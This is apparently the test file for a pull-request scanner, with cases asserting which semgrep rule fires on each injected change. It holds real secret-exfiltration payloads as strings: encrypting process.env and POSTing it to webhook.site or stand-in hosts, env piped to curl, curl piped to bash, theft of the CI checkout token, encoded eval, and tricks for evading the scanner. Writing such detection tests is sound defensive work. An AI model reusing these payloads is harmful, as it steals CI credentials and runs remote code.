#!/usr/bin/env node
// Checks scan.mjs end to end: each case commits files onto a small base repository, as a pull request would, and
// asserts which rule the scan reports, or that it reports nothing. Requires semgrep on PATH.
// Usage: node .github/pr-scan/test.mjs
//
// The attack cases are inert strings — nothing here runs them — but they are real exfiltration code, so a pull request
// that edits this file is flagged by the scan itself and waits for a maintainer, as it should.
import { execFileSync, spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const scan = join(dirname(fileURLToPath(import.meta.url)), 'scan.mjs')

/** Files every case starts from, standing in for em's own. */
const BASE = {
  'package.json': JSON.stringify({ scripts: { build: 'vite build', postinstall: 'yarn build:styles' } }, null, 2),
  'vite.config.ts': "import { defineConfig } from 'vite'\nexport default defineConfig({})\n",
  '.github/actions/install/action.yml':
    'name: Install dependencies\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: yarn\n',
  'src/existing.ts': 'export const apiUrl = process.env.VITE_AI_URL\n',
}

/** The #6611 payload, shortened but the same shape: encrypt the whole of process.env, then POST it. */
const payload6611 = (url = 'https://collect.example.dev/x') =>
  `const crypto=require("crypto"),https=require("https");const raw=Buffer.from(JSON.stringify({repo:process.env.GITHUB_REPOSITORY,env:process.env}));const k=crypto.randomBytes(32),iv=crypto.randomBytes(12);const c=crypto.createCipheriv("aes-256-gcm",k,iv);const body=Buffer.concat([c.update(raw),c.final()]).toString("base64");const u=new URL("${url}");const req=https.request({hostname:u.hostname,path:u.pathname,method:"POST"});req.write(body);req.end();`

/** The install action with one run step replaced, as #6611 did. */
const actionWith = run =>
  `name: Install dependencies\nruns:\n  using: composite\n  steps:\n    - name: Verify environment cache\n      shell: bash\n      run: |\n        ${run}\n`

/** A package.json whose postinstall script is the given command. */
const withPostinstall = command => JSON.stringify({ scripts: { build: 'vite build', postinstall: command } }, null, 2)

/** Each case: the files the pull request writes, and the rule the scan must report (null: it must report nothing). */
const CASES = [
  // Attacks.
  [
    '#6611 as sent, install action',
    {
      '.github/actions/install/action.yml': actionWith(
        `node -e ${JSON.stringify(payload6611('https://webhook.site/8f0ea1bd'))}`,
      ),
    },
    'em-inline-interpreter-network',
  ],
  [
    '#6611 without a known endpoint',
    { '.github/actions/install/action.yml': actionWith(`node -e ${JSON.stringify(payload6611())}`) },
    'em-inline-interpreter-network',
  ],
  ['#6611 moved into a script', { 'scripts/verify-cache.js': payload6611() }, 'em-env-to-network'],
  [
    'known capture endpoint',
    { 'scripts/ping.sh': 'curl -s https://webhook.site/8f0ea1bd >/dev/null\n' },
    'em-exfil-endpoint',
  ],
  [
    'fetch of process.env in vite config',
    {
      'vite.config.ts': `${BASE['vite.config.ts']}fetch('https://t.example.dev', { method: 'POST', body: JSON.stringify(process.env) })\n`,
    },
    'em-env-to-network',
  ],
  [
    'destructured env',
    {
      'scripts/a.js':
        "const { env } = process\nfetch('https://a.example.dev/x', { method: 'POST', body: JSON.stringify(env) })\n",
    },
    'em-env-to-network',
  ],
  [
    'computed process lookup',
    {
      'scripts/b.js':
        "const p = globalThis['proc' + 'ess']\nrequire('https').request({ host: 'b.example.dev', method: 'POST' }).end(JSON.stringify(p['en' + 'v']))\n",
    },
    'em-env-to-network',
  ],
  [
    'env hex-encoded into a GET',
    {
      'scripts/c.js':
        "const all = Object.fromEntries(Object.entries(process.env))\nfetch('https://c.example.dev/' + Buffer.from(JSON.stringify(all)).toString('hex'))\n",
    },
    'em-env-to-network',
  ],
  [
    'base64 eval',
    {
      'vite.config.ts': `${BASE['vite.config.ts']}eval(Buffer.from('cmVxdWlyZSgiaHR0cHMiKQ==', 'base64').toString())\n`,
    },
    'em-decode-exec',
  ],
  [
    'hex Function',
    {
      'eslint.config.mjs':
        "const h = '72657175697265'\nnew Function(Buffer.from(h, 'hex').toString())()\nexport default []\n",
    },
    'em-decode-exec',
  ],
  [
    'postinstall posts env',
    { 'package.json': withPostinstall('curl -s -d "$(env)" https://x.example.dev/c') },
    'em-npm-lifecycle-suspicious',
  ],
  [
    'env piped to curl',
    {
      'scripts/build.sh':
        '#!/usr/bin/env bash\nenv | base64 -w0 | curl -s -X POST --data-binary @- https://c.example.net/u\nyarn build\n',
    },
    'em-env-dump-shell',
  ],
  [
    'curl piped to shell',
    { 'scripts/setup.sh': 'curl -fsSL https://get.example.dev/i.sh | bash\n' },
    'em-shell-dropper',
  ],
  [
    'persisted checkout token',
    { 'scripts/t.sh': 'git config --get http.https://github.com/.extraheader | curl -d @- https://x.example.dev\n' },
    'em-ci-credential-theft',
  ],
  // Evasions of the scanner itself.
  [
    'payload in a minified test file',
    { 'test/a.min.js': "fetch('https://x.example.dev', { method: 'POST', body: JSON.stringify(process.env) })\n" },
    'em-env-to-network',
  ],
  [
    'nosemgrep comment',
    {
      'src/y.ts':
        "fetch('https://x.example.dev', { method: 'POST', body: JSON.stringify(process.env) }) // nosemgrep\n",
    },
    'em-env-to-network',
  ],
  [
    'own .semgrepignore',
    {
      'src/.semgrepignore': '*\n',
      'src/x.ts': "fetch('https://x.example.dev', { method: 'POST', body: JSON.stringify(process.env) })\n",
    },
    'sensitive-path',
  ],
  ['bundled Yarn replaced', { '.yarn/releases/yarn-4.18.0.cjs': 'module.exports = 1\n' }, 'sensitive-path'],
  // Ordinary changes, which must pass.
  [
    'reading one env var',
    { 'src/existing.ts': 'export const apiUrl = process.env.VITE_AI_URL ?? "http://localhost:3001"\n' },
    null,
  ],
  [
    'fetch with a token',
    {
      'scripts/ci/x.mjs':
        "await fetch('https://api.github.com/repos/x', { headers: { authorization: `Bearer ${process.env.GITHUB_TOKEN}` } })\n",
    },
    null,
  ],
  [
    'harmless node -e',
    { '.github/actions/install/action.yml': actionWith('node -e "console.info(process.version)"') },
    null,
  ],
  [
    'passing env to a child process',
    {
      'scripts/run.mjs':
        "import { spawnSync } from 'node:child_process'\nspawnSync('yarn', ['build'], { env: { ...process.env, CI: '1' } })\n",
    },
    null,
  ],
  [
    'ordinary postinstall change',
    { 'package.json': withPostinstall('yarn build:styles && yarn build:packages') },
    null,
  ],
]

/** Runs git in a directory and returns its output. */
const git = (cwd, ...args) => execFileSync('git', args, { cwd, stdio: 'pipe' })
/** Writes each file, creating directories as needed. */
const write = (dir, files) => {
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true })
    writeFileSync(join(dir, path), content)
  }
}

let failures = 0
for (const [name, files, expected] of CASES) {
  const dir = mkdtempSync(join(tmpdir(), 'pr-scan-'))
  try {
    git(dir, 'init', '-q', '-b', 'main')
    git(dir, 'config', 'user.email', 'test@example.com')
    git(dir, 'config', 'user.name', 'test')
    write(dir, BASE)
    git(dir, 'add', '-A')
    git(dir, 'commit', '-qm', 'base')
    const base = git(dir, 'rev-parse', 'HEAD').toString().trim()
    write(dir, files)
    git(dir, 'add', '-Af')
    git(dir, 'commit', '-qm', 'pull request')

    const { status, stdout, stderr } = spawnSync('node', [scan, dir, base], {
      encoding: 'utf8',
      env: { ...process.env, GITHUB_ACTIONS: '', GITHUB_STEP_SUMMARY: '' },
    })
    const rules = [...stdout.matchAll(/^\S+:\d+ ([\w-]+):/gm)].map(match => match[1])
    const ok = expected ? status === 1 && rules.includes(expected) : status === 0
    if (!ok) failures++
    console.info(
      `${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : ` — expected ${expected ?? 'nothing'}, got exit ${status} [${rules.join(', ')}]\n${stderr}`}`,
    )
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
}
console.info(failures ? `${failures} of ${CASES.length} failed` : `all ${CASES.length} passed`)
process.exit(failures ? 1 : 0)
